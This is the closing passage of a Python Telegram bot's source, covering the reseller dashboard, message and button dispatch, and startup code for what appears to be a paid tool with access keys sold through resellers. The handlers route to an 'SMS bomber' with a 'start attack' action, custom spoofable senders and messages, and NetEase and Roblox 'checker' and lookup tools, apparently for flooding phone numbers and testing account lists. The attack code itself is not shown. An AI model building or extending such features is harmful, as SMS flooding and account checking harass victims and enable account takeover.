        logging.error(f"Error in file processing: {e}")
    
    AWAITING_FILE_UPLOAD.discard(user_id)
    context.user_data.pop('remover_option', None)
    await start(update, context)

# ========== RESELLER STATS ==========
async def reseller_stats(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        logging.warning("reseller_stats called with no effective message.")
        return

    user_id = update.effective_user.id
    
    if USER_ROLES.get(user_id) != "reseller":
        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ **Access Denied!** This feature is for resellers only.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ **Access Denied!** This feature is for resellers only.", parse_mode="Markdown")
        return

    # Count keys generated by this reseller
    keys_generated = 0
    for key_data in ACCESS_KEYS.values():
        if key_data.get("created_by") == user_id:
            keys_generated += 1
    
    stats_text = (
        f"💼 **Reseller Dashboard** 💼\n\n"
        f"👤 **Your Stats:**\n"
        f"• User ID: `{user_id}`\n"
        f"• Role: **Reseller**\n"
        f"• Keys Generated: **{keys_generated}**\n"
        f"• Active Users: **0** (tracking coming soon)\n\n"
        f"📊 **Key Management:**\n"
        f"• Generate new keys using the '🔑 Generate Key' option\n"
        f"• Track key usage in future updates\n"
        f"• Earn commissions based on activations\n\n"
        f"✨ **Tips for Success:**\n"
        f"1. Create keys with appropriate durations\n"
        f"2. Share your referral link (coming soon)\n"
        f"3. Monitor your sales performance\n"
        f"4. Contact admin for bulk pricing\n\n"
        f"📞 **Support:** @cluddydumpy"
    )
    
    keyboard = [
        [InlineKeyboardButton("🔑 ɢᴇɴᴇʀᴀᴛᴇ ᴋᴇʏ", callback_data="admin_gen_key")],
        [InlineKeyboardButton("⬅️ ʙᴀᴄᴋ ᴛᴏ ᴍᴀɪɴ ᴍᴇɴᴜ", callback_data="back_to_main_menu")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    if update.callback_query:
        await current_message.edit_text(stats_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(stats_text, reply_markup=reply_markup, parse_mode="Markdown")

# ========== HANDLE UNKNOWN MESSAGES ==========
async def handle_unknown_message(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    
    if user_id in AWAITING_KEY_INPUT:
        await handle_enter_key(update, context)
    elif user_id in AWAITING_KEY_DURATION:
        await handle_key_duration(update, context)
    elif user_id in AWAITING_KEY_COUNT:
        await handle_key_count(update, context)
    elif user_id in AWAITING_REVOKE_USER:
        await handle_revoke_user(update, context)
    elif user_id in AWAITING_ANNOUNCEMENT:
        await handle_announcement(update, context)
    elif user_id in AWAITING_DELETE_KEY:
        await handle_delete_key(update, context)
    elif user_id in AWAITING_ROLE_USER_ID:
        await handle_role_user_id_input(update, context)
    elif user_id in AWAITING_FEEDBACK:
        await handle_feedback(update, context)
    elif user_id in AWAITING_FILE_UPLOAD:
        await handle_file_processing(update, context)
    elif user_id in AWAITING_NETEASE_FILE:
        await handle_netease_check(update, context)
    elif user_id in AWAITING_ROBLOX_FILE:
        await handle_roblox_lookup(update, context)
    elif user_id in AWAITING_SMS_NUMBER:
        await handle_sms_number(update, context)
    elif user_id in AWAITING_SMS_AMOUNT:
        await handle_sms_amount(update, context)
    elif user_id in AWAITING_CUSTOM_SENDER:
        await handle_custom_sender(update, context)
    elif user_id in AWAITING_CUSTOM_MESSAGE:
        await handle_custom_message(update, context)
    else:
        await update.message.reply_text(
            "⚠️ **I don't understand that command!**\n\n"
            "Please use the menu buttons or type /start to see available options.",
            parse_mode="Markdown"
        )

# ========== CALLBACK QUERY HANDLER ==========
async def handle_callback_query(update: Update, context: CallbackContext):
    query = update.callback_query
    await query.answer()
    
    data = query.data
    
    try:
        if data == "show_generate_menu":
            await generate_menu(update, context)
        elif data == "database_menu":
            await database_menu(update, context)
        elif data.startswith("generate:"):
            await generate_file(update, context)
        elif data == "show_stats":
            await show_stats(update, context)
        elif data == "prompt_key":
            await prompt_for_key(update, context)
        elif data == "start_encryption":
            await start_encryption(update, context)
        elif data.startswith("enc_method_"):
            await handle_enc_method_callback(update, context)
        elif data.startswith("enc_page_"):
            await enc_handle_pagination(update, context)
        elif data == "cancel_encryption_conv":
            await cancel_encryption(update, context)
        elif data == "url_duplicate_remover":
            await url_duplicate_remover_menu(update, context)
        elif data == "remove_urls":
            await start_url_removal(update, context)
        elif data == "remove_duplicates":
            await start_duplicate_removal(update, context)
        elif data == "checker_tools_menu":
            await checker_tools_menu(update, context)
        elif data == "netease_checker":
            await netease_checker_menu(update, context)
        elif data == "roblox_lookup":
            await roblox_lookup_menu(update, context)
        elif data == "show_admin_panel":
            await admin_panel(update, context)
        elif data == "admin_gen_key" or data == "admin_gen_key_single":
            await generate_key_command(update, context)
        elif data == "admin_gen_key_multi":
            await generate_key_command(update, context)
        elif data == "admin_users":
            await user_list(update, context)
        elif data == "admin_revoke":
            await revoke_access(update, context)
        elif data == "admin_announce":
            await send_announcement(update, context)
        elif data == "admin_delete_single_key":
            await prompt_delete_single_key(update, context)
        elif data == "show_maintenance_options":
            await show_maintenance_options(update, context)
        elif data == "admin_turn_on_maintenance":
            await admin_turn_on_maintenance(update, context)
        elif data == "admin_turn_off_maintenance":
            await admin_turn_off_maintenance(update, context)
        elif data == "admin_manage_roles":
            await admin_manage_roles(update, context)
        elif data == "admin_prompt_role_user_id":
            await admin_prompt_role_user_id(update, context)
        elif data.startswith("assign_role:"):
            await admin_assign_selected_role(update, context)
        elif data == "show_db_status":
            await database_status(update, context)
        elif data == "prompt_feedback":
            await prompt_feedback(update, context)
        elif data == "show_help":
            await show_help(update, context)
        elif data == "cancel_action":
            await cancel_action(update, context)
        elif data == "back_to_main_menu":
            await back_to_main_menu(update, context)
        elif data == "reseller_stats":
            await reseller_stats(update, context)
        elif data == "sms_bomber_menu":
            await sms_bomber_menu(update, context)
        elif data == "sms_start_attack":
            await sms_start_attack(update, context)
        elif data == "sms_service_selection":
            await sms_service_selection_menu(update, context)
        elif data == "sms_info":
            await sms_info(update, context)
        elif data.startswith("sms_toggle_"):
            await sms_toggle_service(update, context)
        elif data == "sms_select_all":
            await sms_select_all(update, context)
        elif data == "sms_clear_all":
            await sms_clear_all(update, context)
        elif data == "sms_skip_sender":
            await sms_skip_sender(update, context)
        elif data == "sms_skip_message":
            await sms_skip_message(update, context)
        else:
            await query.message.edit_text(
                "⚠️ **Unknown button action!**\n\nPlease try again or use /start.",
                parse_mode="Markdown"
            )
    except Exception as e:
        logging.error(f"Error in callback query handler for data {data}: {e}")
        try:
            await query.message.edit_text(
                f"❌ **An error occurred!**\n\n`{str(e)}`\n\nPlease try again or contact support.",
                parse_mode="Markdown"
            )
        except:
            pass

# ========== MAIN FUNCTION ==========
def main():
    """Start the bot."""
    load_existing_data()
    
    application = Application.builder().token(TOKEN).build()
    
    # Conversation handler for encryption
    enc_conv_handler = ConversationHandler(
        entry_points=[CallbackQueryHandler(start_encryption, pattern="^start_encryption$")],
        states={
            SELECTING_ENC_METHOD: [
                CallbackQueryHandler(handle_enc_method_callback, pattern="^enc_method_"),
                CallbackQueryHandler(enc_handle_pagination, pattern="^enc_page_"),
                CallbackQueryHandler(cancel_encryption, pattern="^cancel_encryption_conv$"),
                MessageHandler(filters.TEXT & ~filters.COMMAND, select_enc_method)
            ],
            SELECTING_ENC_COUNT: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, select_enc_count)
            ],
            UPLOADING_ENC_FILE: [
                MessageHandler(filters.Document.ALL, handle_enc_file_upload)
            ],
        },
        fallbacks=[
            CallbackQueryHandler(cancel_encryption, pattern="^cancel_encryption_conv$"),
            CommandHandler("cancel", cancel_encryption)
        ],
        allow_reentry=True
    )
    
    application.add_handler(enc_conv_handler)
    
    # Command handlers
    application.add_handler(CommandHandler("start", start))
    application.add_handler(CommandHandler("stats", show_stats))
    application.add_handler(CommandHandler("help", show_help))
    application.add_handler(CommandHandler("cancel", cancel_action))
    
    # Callback query handler
    application.add_handler(CallbackQueryHandler(handle_callback_query))
    
    # Message handlers for various states
    application.add_handler(MessageHandler(filters.TEXT & filters.Regex(r'^[0-9]+$') & filters.Regex(r'^[0-9]+$'), handle_unknown_message))
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_unknown_message))
    application.add_handler(MessageHandler(filters.Document.ALL, handle_unknown_message))
    
    # Start the bot
    logging.info("Bot is starting...")
    application.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == '__main__':
    main()